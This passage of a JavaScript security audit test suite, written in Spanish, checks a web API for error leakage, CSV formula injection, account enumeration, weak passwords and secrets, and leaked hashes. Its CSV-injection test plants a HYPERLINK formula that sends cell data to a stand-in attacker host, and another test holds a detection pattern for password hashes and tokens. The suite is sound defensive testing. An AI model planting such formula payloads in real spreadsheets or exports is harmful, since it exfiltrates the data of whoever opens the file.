    (await pre.del(`/analisis-polizas/${ajenaPoliza}`)).status,
    (await pre.patch(`/analisis/${anTc1}/configuracion`, { porcentajeAdminExterno: '1' })).status,
    (await pre.post(`/items/${ajenoItem}/componentes`, { idComponente: usd })).status,
    (await pre.post(`/planillas/${ctxF.plI}/duplicar`, { idProyectoDestino: ctxF.p1 })).status,
  ];
  v(r.every((s) => s === 403), r.join(','));
  return { obtenido: r.join(', ') };
});
await caso('S09', M6, 'Fuga de errores', 'Errores internos no exponen detalles', 'Mensaje genérico sin traza ni SQL', async (v) => {
  const r = await A.patch(`/item-componentes/${sql1(`SELECT id_item_componente FROM item_componente WHERE id_item=:'p1'`, itRb)}`, { cantidad: '9999999999', costoUnitarioOriginal: '999999999999' });
  const txt = JSON.stringify(r.body);
  v(!/at |prisma|SELECT|stack|\.ts:/i.test(txt), txt);
  return { obtenido: `${r.status} ${txt}` };
});
await caso('S10', M6, 'Exportación CSV', 'Inyección de fórmulas en exportación CSV del catálogo', 'Valores que empiezan con = + - @ neutralizados', async (v) => {
  await A.post('/componentes', { codigoComponente: 'CSV-INJ', descripcion: '=HYPERLINK("http://atacante.test/?d="&A1,"Ver")', tipoComponente: 'BIEN', idUnidadMedida: un.u });
  const r = await A.get('/componentes/exportar?formato=csv&q=CSV-INJ', { bin: true });
  const linea = r.body.toString().split('\n').find((l) => l.includes('CSV-INJ')) ?? '';
  const peligrosa = /,"?=HYPERLINK/.test(linea);
  v(!peligrosa, `línea exportada: ${linea}`);
  const d = peligrosa
    ? defecto({
        codigo: 'D-S10',
        modulo: M6,
        titulo: 'Inyección de fórmulas (CSV injection) en la exportación CSV del catálogo',
        descripcion: 'Descripciones o códigos que comienzan con =, +, - o @ se exportan sin neutralizar. Al abrir el CSV en Excel se interpretan como fórmulas (p. ej. HYPERLINK para exfiltrar datos o DDE).',
        pasos: '1) Crear componente con descripción =HYPERLINK(...). 2) GET /componentes/exportar?formato=csv. 3) Abrir en Excel.',
        esperado: 'Prefijar con apóstrofo o espacio los valores que empiezan con = + - @',
        obtenido: linea,
        severidad: 'MEDIO',
        prioridad: 'Media',
        impacto: 'Un usuario con permiso de catálogo (o una importación) puede plantar fórmulas que se ejecutan en el equipo de quien exporta.',
        recomendacion: 'Sanitizar celdas de texto en la exportación CSV (y validar en la importación).',
      })
    : null;
  return { obtenido: linea, defectos: d ? [d] : [] };
});
await caso('S11', M6, 'Enumeración', 'Enumeración de cuentas por mensaje de bloqueo', 'Mismo mensaje para cuentas existentes e inexistentes', async (v) => {
  const ex = [];
  for (let i = 0; i < 6; i++) ex.push((await new Cliente(`enum${i}`).post('/auth/login', { email: 'e2e-auth@auditoria.test', password: 'Mala-Clave-1' })).body.codigo);
  const no = [];
  for (let i = 0; i < 6; i++) no.push((await new Cliente(`enumN${i}`).post('/auth/login', { email: 'inexistente@auditoria.test', password: 'Mala-Clave-1' })).body.codigo);
  const distinto = ex.at(-1) !== no.at(-1);
  v(!distinto, `existente: ${ex.at(-1)} / inexistente: ${no.at(-1)}`);
  const d = distinto
    ? defecto({
        codigo: 'D-S11',
        modulo: M6,
        titulo: 'El mensaje de cuenta bloqueada permite enumerar correos registrados',
        descripcion: 'Tras 5 intentos fallidos, una cuenta existente responde CUENTA_BLOQUEADA mientras que un correo inexistente sigue respondiendo CREDENCIALES_INVALIDAS.',
        pasos: '6 intentos fallidos contra un correo existente y otro inexistente.',
        esperado: 'Respuesta indistinguible',
        obtenido: `${ex.at(-1)} vs ${no.at(-1)}`,
        severidad: 'BAJO',
        prioridad: 'Baja',
        impacto: 'Permite confirmar qué correos tienen cuenta (insumo para phishing o fuerza bruta dirigida).',
        recomendacion: 'Responder el mismo mensaje genérico; informar el bloqueo solo por canal seguro o tras autenticarse.',
      })
    : null;
  return { obtenido: `${ex.join(',')} | ${no.join(',')}`, defectos: d ? [d] : [] };
});
await caso('S12', M6, 'Contraseñas', 'Política de contraseñas y cambio', 'Débil → 400; reutilizar la actual → 422', async (v) => {
  const d = (await A.post('/usuarios', { nombre: 'a', apellido: 'b', email: 'debil@auditoria.test', passwordTemporal: '12345678', rolesGlobales: [] })).status;
  const igual = (await A.post('/auth/password', { actual: 'Auditoria-Admin-2026', nueva: 'Auditoria-Admin-2026', confirmacion: 'Auditoria-Admin-2026' })).status;
  v(d === 400 && igual === 422, `${d}/${igual}`);
  return { obtenido: `débil ${d}; misma ${igual}` };
});
await caso('S13', M6, 'Secretos', 'La API no arranca con secretos débiles o ausentes', 'Arranque rechazado con mensaje', async (v) => {
  const r = spawnSync('node', ['dist/main.js'], { cwd: join(RAIZ, 'apps/api'), env: { PATH: process.env.PATH, DATABASE_URL: ENV.DATABASE_URL, JWT_SECRET: 'corta', MFA_ENCRYPTION_KEY: 'x', PORT: '4999' }, encoding: 'utf8', timeout: 20000 });
  const msg = (r.stderr + r.stdout).match(/Configuración inválida[\s\S]{0,200}/)?.[0] ?? '';
  v(r.status !== 0 && /JWT_SECRET/.test(msg) && /MFA_ENCRYPTION_KEY/.test(msg), msg);
  return { obtenido: msg.replace(/\n/g, ' ') };
});
await caso('S14', M6, 'Datos sensibles', 'Barrido de respuestas buscando hashes, secretos o tokens', 'Ninguna respuesta los contiene', async (v) => {
  const rutas = ['/usuarios?pageSize=200', `/usuarios/${ctxF.u.pre}`, '/auditoria?pageSize=200', `/proyectos/${ctxF.p1}`, `/planillas/${ctxF.plI}`, '/auth/me', '/auth/sesiones', '/roles', '/usuarios/opciones'];
  const mal = [];
  for (const r of rutas) {
    const t = JSON.stringify((await A.get(r)).body);
    if (/\$argon2|v1:[A-Za-z0-9+/=]{8,}:|refreshTokenHash|mfaSecretCifrado|passwordHash"\s*:\s*"[^[]/.test(t)) mal.push(r);
  }
  v(!mal.length, mal.join(','));
  return { obtenido: `${rutas.length} rutas; con datos sensibles: ${mal.length}` };
});

writeFileSync(join(EVID, 'contexto-tecnica.json'), JSON.stringify(salida, null, 2));
guardar('tecnica', { salida });
